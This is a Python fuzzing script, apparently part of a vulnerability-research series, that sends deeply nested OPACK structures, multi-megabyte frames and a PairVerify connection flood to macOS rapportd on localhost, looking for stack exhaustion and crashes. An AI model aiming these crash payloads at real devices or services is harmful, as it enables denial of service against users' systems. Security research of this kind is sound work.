#!/usr/bin/env python3
"""
Deep fuzz: OPACK recursion depth + LargeReceivePairVerify multi-MB path.

Follows from Phase 5.1 / 5.2 — tests two remaining angles:

1. OPACK recursion: nested dicts and arrays to find stack-exhaustion.
2. Large bodies: ftype 0x05 with body > 16 KiB to hit LargeReceivePairVerify.

SAFETY: 127.0.0.1 only.
"""
from __future__ import annotations
import os
import socket
import subprocess
import sys
import time
import struct

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from opack import enc as opack_enc


def tlv(t: int, v: bytes) -> bytes:
    out = bytearray()
    i = 0
    while i < len(v) or (i == 0 and len(v) == 0):
        chunk = v[i:i + 0xFF]
        out.append(t & 0xFF); out.append(len(chunk)); out.extend(chunk)
        i += len(chunk)
        if len(chunk) == 0 or len(chunk) < 0xFF:
            break
    return bytes(out)


def valid_m1() -> bytes:
    return tlv(0x06, b"\x01") + tlv(0x03, os.urandom(32)) + tlv(0x19, b"\x01")


def build_nested_dict(depth: int) -> dict:
    cur: dict = {"_pd": valid_m1()}
    for _ in range(depth):
        cur = {"n": cur}
    return cur


def build_nested_array(depth: int) -> list:
    x: list = [valid_m1()]
    for _ in range(depth):
        x = [x]
    return x


def frame_head(ftype: int, body_len: int) -> bytes:
    """Standard 4-byte frame header: [ftype][len u24 BE]."""
    if body_len <= 0xFFFFFF:
        return bytes([ftype & 0xFF, (body_len >> 16) & 0xFF,
                      (body_len >> 8) & 0xFF, body_len & 0xFF])
    raise ValueError(f"body too big for small-frame header: {body_len}")


def large_frame_head(ftype: int, body_len: int) -> bytes:
    """Large-frame header — uses FFFFFF marker then 8-byte length.
    Phase 4 symbol inspection: LargeReceive* variants accept frames with
    the oversize marker. Exact wire format is inferred; try two shapes.
    """
    # Shape A: ftype | FF FF FF | 8-byte BE length
    return bytes([ftype & 0xFF, 0xFF, 0xFF, 0xFF]) + struct.pack(">Q", body_len)


def rapportd_pid() -> int:
    try:
        return int(subprocess.check_output(["pgrep", "-x", "rapportd"],
                                           text=True).strip().split()[0])
    except Exception:
        return -1


def send_body(ftype: int, body: bytes, large: bool = False,
              hold: float = 0.4) -> tuple[bytes, bytes, Exception | None]:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(4.0)
    try:
        s.connect(("127.0.0.1", 49152))
        greet = s.recv(4)
        if large:
            pkt = large_frame_head(ftype, len(body)) + body
        else:
            pkt = frame_head(ftype, len(body)) + body
        # Send in chunks for big payloads
        mv = memoryview(pkt)
        chunk = 64 * 1024
        for off in range(0, len(mv), chunk):
            s.sendall(mv[off:off + chunk])
        time.sleep(hold)
        try:
            reply = s.recv(65535)
        except socket.timeout:
            reply = b""
        return greet, reply, None
    except Exception as e:
        return b"", b"", e
    finally:
        s.close()


def log_tail(seconds: int = 20) -> str:
    return subprocess.check_output(
        ["/usr/bin/log", "show",
         "--last", f"{seconds}s",
         "--predicate", 'process == "rapportd"',
         "--info", "--debug", "--style", "compact"],
        text=True, errors="replace",
    )


def raw_nested_dict(depth: int, innermost: bytes) -> bytes:
    """Build OPACK-encoded nested dict bytes directly, bypassing Python recursion.
    Format per depth: 0xE1 (dict with 1 entry) 0x41 'n' <inner>
    """
    key_n = b"\x41n"  # string len 1 = 0x41, 'n'
    # innermost wrapped in {"_pd": <tlv>}
    # use iterative concatenation
    buf = bytearray(innermost)
    head = b"\xE1\x43_pd"  # never used here; we wrap inner differently below
    # Actually: start with {"_pd": TLV8} bytes
    inner = bytearray(b"\xE1\x43_pd")
    # append data TLV for innermost (tlv is bytes)
    # innermost is already valid TLV8 bytes; encode as OPACK data
    n = len(innermost)
    if n <= 0x20:
        inner.append(0x70 + n)
    elif n <= 0xFF:
        inner.append(0x91); inner.append(n)
    else:
        raise ValueError("innermost too big for simple path")
    inner.extend(innermost)
    # Wrap N times in {"n": ...}
    for _ in range(depth):
        wrap = bytearray(b"\xE1\x41n")
        wrap.extend(inner)
        inner = wrap
    return bytes(inner)


def raw_nested_array(depth: int) -> bytes:
    """OPACK array-of-array nested 'depth' times, innermost contains null."""
    inner = bytearray(b"\x03")  # null
    for _ in range(depth):
        wrap = bytearray(b"\xD1")  # array with 1 entry
        wrap.extend(inner)
        inner = wrap
    return bytes(inner)


def test_recursion():
    print("\n=== OPACK recursion depth ===")
    pid0 = rapportd_pid()
    # Raw-bytes test: send ftype 0x05 with {"_pd": tlv8} deeply wrapped in
    # {"n": ...} layers. The _pd is buried and likely NOT extracted by the
    # server (which looks for top-level _pd), so we're specifically testing
    # the OPACK DECODER'S behavior on nested objects.
    tlv = valid_m1()
    for depth in [10, 100, 1000, 5000, 10000, 50000, 100000]:
        body = raw_nested_dict(depth, tlv)
        try:
            greet, reply, err = send_body(0x05, body, hold=0.7)
        except Exception as e:
            print(f"  raw_dict depth={depth:7d}: send err={e}")
            continue
        pid_now = rapportd_pid()
        dead = "  *** PID CHANGED ***" if pid_now != pid0 else ""
        head = reply[:12].hex() if reply else "none"
        err_str = f" err={err}" if err else ""
        print(f"  raw_dict depth={depth:7d}: bodylen={len(body):8d} reply={head}{err_str}{dead}")
        if pid_now != pid0:
            return
        time.sleep(0.3)

    print("--- raw nested arrays ---")
    for depth in [10, 100, 1000, 5000, 10000, 50000]:
        body_inner = raw_nested_array(depth)
        # wrap in {"_pd": tlv8, "deep": nested_array}
        # hand-encode: {"_pd": <tlv8 as data>, "deep": <nested_array raw>}
        pd_key = b"\xE2\x43_pd"  # dict with 2 entries, then key
        tlv = valid_m1()
        # we'll encode: 0xE2 0x43 '_pd' <data tlv> 0x44 'deep' <raw>
        key1 = b"\x43_pd"
        key2 = b"\x44deep"
        val1 = bytes([0x91, len(tlv)]) + tlv
        body = b"\xE2" + key1 + val1 + key2 + body_inner
        try:
            greet, reply, err = send_body(0x05, body, hold=0.7)
        except Exception as e:
            print(f"  raw_arr depth={depth:7d}: send err={e}")
            continue
        pid_now = rapportd_pid()
        dead = "  *** PID CHANGED ***" if pid_now != pid0 else ""
        head = reply[:12].hex() if reply else "none"
        err_str = f" err={err}" if err else ""
        print(f"  raw_arr depth={depth:7d}: bodylen={len(body):8d} reply={head}{err_str}{dead}")
        if pid_now != pid0:
            return
        time.sleep(0.3)

    # keep old tests for comparison
    print("--- python-encoder dict (hits python limit ~500) ---")
    for depth in [5, 10, 20, 50, 100, 200]:
        try:
            d = build_nested_dict(depth)
            body = opack_enc(d)
        except RecursionError:
            print(f"  py_dict depth={depth:5d}: python RecursionError during encode")
            continue
        try:
            greet, reply, err = send_body(0x05, body, hold=0.5)
        except Exception as e:
            print(f"  dict depth={depth:5d}: send err={e}")
            continue
        pid_now = rapportd_pid()
        dead = "  *** PID CHANGED ***" if pid_now != pid0 else ""
        if err:
            print(f"  dict depth={depth:5d}: bodylen={len(body):6d} ERR={err}{dead}")
        else:
            head = reply[:8].hex() if reply else "none"
            print(f"  dict depth={depth:5d}: bodylen={len(body):6d} reply={head}{dead}")
        if pid_now != pid0:
            return
        time.sleep(0.2)
    for depth in [10, 50, 100, 500, 2000, 10000]:
        try:
            x = build_nested_array(depth)
            body = opack_enc({"_pd": valid_m1(), "nested": x})
        except RecursionError:
            print(f"  arr  depth={depth:5d}: python RecursionError during encode")
            continue
        try:
            greet, reply, err = send_body(0x05, body, hold=0.5)
        except Exception as e:
            print(f"  arr  depth={depth:5d}: send err={e}")
            continue
        pid_now = rapportd_pid()
        dead = "  *** PID CHANGED ***" if pid_now != pid0 else ""
        head = reply[:8].hex() if reply else "none"
        print(f"  arr  depth={depth:5d}: bodylen={len(body):6d} reply={head}{dead}")
        if pid_now != pid0:
            return
        time.sleep(0.2)


def test_large_body():
    print("\n=== Large body — small frame header ===")
    pid0 = rapportd_pid()
    # Start modest: small-header u24 (max 16MiB-1) — many framers cap at 16 KiB
    # but LargeReceive* paths accept up to 16 MiB.
    for size_kb in [16, 64, 256, 1024, 4096, 8192, 15000]:
        payload = b"A" * (size_kb * 1024)
        body = opack_enc({"_pd": valid_m1(), "junk": payload})
        try:
            greet, reply, err = send_body(0x05, body, hold=1.5)
        except Exception as e:
            print(f"  small-hdr bodylen={len(body):8d}: err={e}")
            continue
        pid_now = rapportd_pid()
        dead = "  *** PID CHANGED ***" if pid_now != pid0 else ""
        reply_hex = reply[:12].hex() if reply else "none"
        err_str = f" err={err}" if err else ""
        print(f"  small-hdr bodylen={len(body):8d}: reply={reply_hex}{err_str}{dead}")
        if pid_now != pid0:
            return
        time.sleep(0.3)


def test_stress_rate():
    """Short sustained rate test — how fast can we drive PairVerifySign?"""
    print("\n=== PairVerifySign rate (sustained M1 flood, 5 sec) ===")
    pid0 = rapportd_pid()
    pk = os.urandom(32)
    blob = tlv(0x06, b"\x01") + tlv(0x03, pk) + tlv(0x19, b"\x01")
    body = opack_enc({"_pd": blob})
    pkt = frame_head(0x05, len(body)) + body
    t0 = time.time()
    sent = 0
    success = 0
    while time.time() - t0 < 5.0:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(1.5)
        try:
            s.connect(("127.0.0.1", 49152))
            s.recv(4)
            s.sendall(pkt)
            r = s.recv(65535)
            if r and r[0] == 0x06:
                success += 1
        except Exception:
            pass
        finally:
            s.close()
        sent += 1
    dur = time.time() - t0
    pid_now = rapportd_pid()
    dead = "  *** PID CHANGED ***" if pid_now != pid0 else ""
    print(f"  sent={sent}, success(M2 received)={success} in {dur:.2f}s "
          f"= {success/dur:.1f} sign/s{dead}")


def main():
    mode = sys.argv[1] if len(sys.argv) > 1 else "all"
    if mode in ("all", "rec"):
        test_recursion()
    if mode in ("all", "large"):
        test_large_body()
    if mode in ("all", "rate"):
        test_stress_rate()

    # Print any panic-flavored log lines from last 30s
    out = log_tail(30)
    for line in out.splitlines()[-300:]:
        lo = line.lower()
        if any(s in lo for s in ("kOverrunErr", "kMalformedErr",
                                  "autobugcapture", "fault", "panic",
                                  "abort", "crash")):
            print("LOG:", line[-200:])


if __name__ == "__main__":
    main()
